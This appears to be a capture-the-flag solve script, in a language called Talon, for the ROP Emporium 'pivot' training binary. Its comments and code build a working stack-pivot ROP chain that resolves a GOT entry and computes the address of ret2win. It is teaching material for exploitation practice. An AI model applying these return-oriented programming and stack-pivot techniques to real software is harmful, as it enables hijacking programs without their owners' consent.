# pivot (ROP Emporium, x86-64) solved in Talon.
#
# main() asks for a 16 MiB buffer and hands pwnme() the address of a foothold
# 64 KiB below its end. pwnme prints that address, reads 256 bytes of "ROP
# chain" into it, then reads 64 bytes into a 32-byte stack buffer, so 40 bytes
# reach the saved return address.
#
# Two things are needed to use the foothold:
#
#   - a pivot: pop rax; ret puts the printed address in rax, and
#     xchg rsp, rax; ret makes it the stack, so the chain that lands there runs;
#   - libpivot's address, which changes on every run. foothold_function() and
#     ret2win() live in that library, and their distance never changes, so the
#     chain does the arithmetic itself: call foothold_function@plt once to make
#     the loader fill in its GOT entry, read that entry back with
#     mov rax, qword ptr [rax]; ret, add the distance with add rax, rbp; ret,
#     and jump there with call rax.
#
# The program is driven twice: the first round only resolves the GOT entry and
# returns to main, which starts it again with a new foothold; the second round
# pivots into a chain that ends in ret2win().
#
# Run from the repository root on Linux:
#   talon run examples/ctf/pivot/solve.talon

let elf = Elf("./examples/ctf/pivot/pivot")
let lib = Elf("./examples/ctf/pivot/libpivot.so")
let gadgets = ROP("./examples/ctf/pivot/pivot")

let pop_rax = gadgets.find_gadget("pop rax; ret")
let pop_rbp = gadgets.find_gadget("pop rbp; ret")
let pivot_rsp = gadgets.find_gadget("xchg rsp, rax; ret")
let load_rax = gadgets.find_gadget("mov rax, qword ptr [rax]; ret")
let add_rax_rbp = gadgets.find_gadget("add rax, rbp; ret")
let call_rax = gadgets.find_gadget("call rax")
let align = gadgets.find_gadget("ret")

let foothold_plt = elf.plt["foothold_function"]
let foothold_got = elf.got["foothold_function"]
let main = elf.symbols["main"]

# ret2win is this far above foothold_function in libpivot, whatever its base.
let distance = lib.symbols["ret2win"] - lib.symbols["foothold_function"]

let p = process("./pivot", cwd: "./examples/ctf/pivot")

# The first prompt carries the address the foothold buffer was given.
recvuntil(p, b"pivot: ")
let first = int(strip(str(recvline(p))))

# A stack smash that turns the foothold into the stack. Every stage is sent
# without a newline and at exactly the size the target reads, so nothing is left
# in the pipe to be picked up by the next read.
let smash = cyclic(40) + p64(pop_rax) + p64(first) + p64(pivot_rsp)
recvuntil(p, b"> ")
send(p, p64(foothold_plt) + p64(main))
recvuntil(p, b"> ")
send(p, smash)

# main has started again with a fresh foothold, and the GOT entry is filled in.
recvuntil(p, b"pivot: ")
let second = int(strip(str(recvline(p))))

# The chain that lands in the foothold: rax = foothold_function(), then add the
# distance to reach ret2win(). The bare ret before the call keeps the stack
# 16-byte aligned for the library's own calls.
let chain = p64(pop_rax) + p64(foothold_got) + p64(load_rax)
chain = chain + p64(pop_rbp) + p64(distance) + p64(add_rax_rbp)
chain = chain + p64(align) + p64(call_rax)

recvuntil(p, b"> ")
send(p, chain)
recvuntil(p, b"> ")
send(p, cyclic(40) + p64(pop_rax) + p64(second) + p64(pivot_rsp))
print(str(recvuntil(p, b"}")))
